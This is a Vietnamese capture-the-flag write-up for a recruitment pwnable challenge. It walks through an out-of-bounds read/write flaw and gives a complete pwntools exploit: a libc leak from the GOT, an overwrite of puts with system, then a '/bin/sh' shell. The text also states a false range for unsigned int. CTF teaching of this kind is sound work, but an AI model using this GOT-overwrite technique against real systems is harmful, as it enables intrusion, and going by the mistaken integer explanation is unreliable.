# tiem_bimbim_cua_HNAIW---Write-up-----KCSC Recruitment 2027
Hướng dẫn cách giải bài tiem_bimbim_cua_HNAIW cho anh em mới chơi pwnable.

**Author:** Nguyễn Cao Nhân aka Nhân Sigma

**Category:** Binary Exploitation

**Date:** 21/12/2026

## 1. Mục tiêu
Đầu tiên là ta kiểm tra các lớp phòng vệ

<img width="368" height="160" alt="image" src="https://github.com/user-attachments/assets/0918ea3f-6463-4b80-99c4-6d6bc2612001" />

Tiếp theo là ta sẽ đọc code

```C
int __cdecl main(int argc, const char **argv, const char **envp)
{
  __int64 v4; // [rsp+0h] [rbp-20h] BYREF
  __int64 v5; // [rsp+8h] [rbp-18h] BYREF
  __int64 v6; // [rsp+10h] [rbp-10h] BYREF
  int v7; // [rsp+1Ch] [rbp-4h] BYREF

  setup(argc, argv, envp);
  puts("[*] Chao mung den voi TIEM BIMBIM CUA HNAIW");
  while ( 1 )
  {
    menu();
    if ( (unsigned int)__isoc99_scanf("%d", &v7) != 1 )
      break;
    switch ( v7 )
    {
      case 1:
        printf("vi tri: ");
        if ( (unsigned int)__isoc99_scanf("%lu", &v6) != 1 )
          return 0;
        printf("gia tri: ");
        if ( (unsigned int)__isoc99_scanf("%lx", &v5) != 1 )
          return 0;
        if ( 8 * (int)v6 <= 31 )
        {
          table[v6] = v5;        // Write 
          printf("[+] da cap nhat bang gia\n");
        }
        else
        {
          printf("[-] OOB write blocked\n");
        }
        break;
      case 2:
        printf("vi tri: ");
        if ( (unsigned int)__isoc99_scanf("%lu", &v4) != 1 )
          return 0;
        if ( 8 * (int)v4 <= 31 )
          printf("gia tri: %#lx\n", table[v4]);        // Read
        else
          printf("[-] OOB read blocked\n");
        break;
      case 3:
        printf("loi nhan: ");
        if ( (unsigned int)__isoc99_scanf("%63s", note) != 1 )
          return 0;
        has_note = 1;
        printf("[+] da luu loi nhan\n");
        break;
      case 4:
        if ( has_note )
          puts(note);
        else
          printf("[-] loi nhan trong\n");
        break;
      case 5:
        printf("Hen gap lai!\n");
        return 0;
      default:
        printf("[-] lua chon khong hop le\n");
        break;
    }
  }
  return 0;
}
```

Tổng kết là ta có lỗi **OOB** với Write và Read bất kì đâu trong vùng `.bss`. Ở mục menu 3 nó cho phép ta ghi vào `note` sau đó gọi `puts(note)` ở menu 4. Vậy ý tưởng của ta ở đây là thay `got` của `puts` thành `system` và gọi `system(note)` là get shell.

Ở bài này lúc nhập không cho phép ta nhập số âm

```C
if ( (unsigned int)__isoc99_scanf("%lu", &XX) != 1 )
```

Nhưng mà mấy thằng này được khai báo bằng kiểu `int` là cho phép âm tức là nó sẽ tự bù trừ lẫn nhau, bởi vì giới hạn của `unsigned int` là từ **-4,294,967,295** đến **4,294,967,295**. Còn giới hạn của `int` là **-2,147,483,647** đến **2,147,483,647** nên khi nhập âm vào đó thì nó sẽ thành số siêu lớn nhưng sẽ quay lại là âm ngay bởi vì nó là số `int`. Ok bài chỉ đơn giản vậy thôi bắt tay vô làm nào

## 2. Cách thực thi
Đầu tiên là cần leak được libc để tìm `system`

Mình sẽ kiểm tra xem từ `table` đến `got` chứa libc là cách bao xa

<img width="1153" height="490" alt="image" src="https://github.com/user-attachments/assets/caa751d6-cf2c-412e-b5e3-cfe6d7ccff7c" />

Vậy là ta cần nhập `-16` để tới được `puts` có libc ở đó

```Python
p.sendlineafter(b'> ', b'2')
p.sendlineafter(b': ', b'-16')

p.recvuntil(b'gia tri: ')
leak_libc = int(p.recv(14), 16)
log.success(f'Leak Libc : {hex(leak_libc)}')
libc.address = leak_libc - 0x879d0
log.success(f'Libc Base : {hex(libc.address)}')
```

Sau khi có libc thì ta sẽ tiến thành ghi đè vào `got` của `puts`. Thêm 1 điều là bởi vì `v5` nó nhập vào là dạng `%lx` tức là sẽ thêm 1 tiền tố `0x` vào trước mỗi số khi nhập nên ta sẽ loại bỏ tiền tố `0x` ở đầu `system` rồi mới nhập vào

```Python
system = libc.symbols['system']
target = f"{system:x}"
log.success(f'System : {target}')

p.sendlineafter(b'> ', b'1')
p.sendlineafter(b': ', b'-16')
p.sendlineafter(b': ', target)
```

<img width="1136" height="145" alt="image" src="https://github.com/user-attachments/assets/40e92bd8-98be-450a-bb70-1f7975526798" />

Tới đây là xong, giờ ta chỉ cần nhập chuỗi `/bin/sh` vào `note` rồi gọi `puts` là lụm shell

```Python
p.sendlineafter(b'> ', b'3')
p.sendlineafter(b'loi nhan: ', b'/bin/sh')

p.sendlineafter(b'> ', b'4')
```

<img width="1600" height="347" alt="image" src="https://github.com/user-attachments/assets/84ebf725-d9ad-4d06-8db2-8af80fe71728" />

Bài này là 1 bài **Over Read Write** điểm hình thôi, không có gì quá khó cả, cái khó là phần nhập vào `v5` với tham số `%lx`. 🐧.

## 3. Exploit

```Python
from pwn import *

exe = ELF("chall_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")

context.binary = exe

p = process('./chall_patched')
# p = remote('62.171.183.36', 30017)

p.sendlineafter(b'> ', b'2')
p.sendlineafter(b': ', b'-16')

p.recvuntil(b'gia tri: ')
leak_libc = int(p.recv(14), 16)
log.success(f'Leak Libc : {hex(leak_libc)}')
libc.address = leak_libc - 0x879d0
log.success(f'Libc Base : {hex(libc.address)}')

system = libc.symbols['system']
target = f"{system:x}"
log.success(f'System : {target}')

p.sendlineafter(b'> ', b'1')
p.sendlineafter(b': ', b'-16')
p.sendlineafter(b': ', target)

p.sendlineafter(b'> ', b'3')
p.sendlineafter(b'loi nhan: ', b'/bin/sh')

p.sendlineafter(b'> ', b'4')

# 4294967295

p.interactive()
```
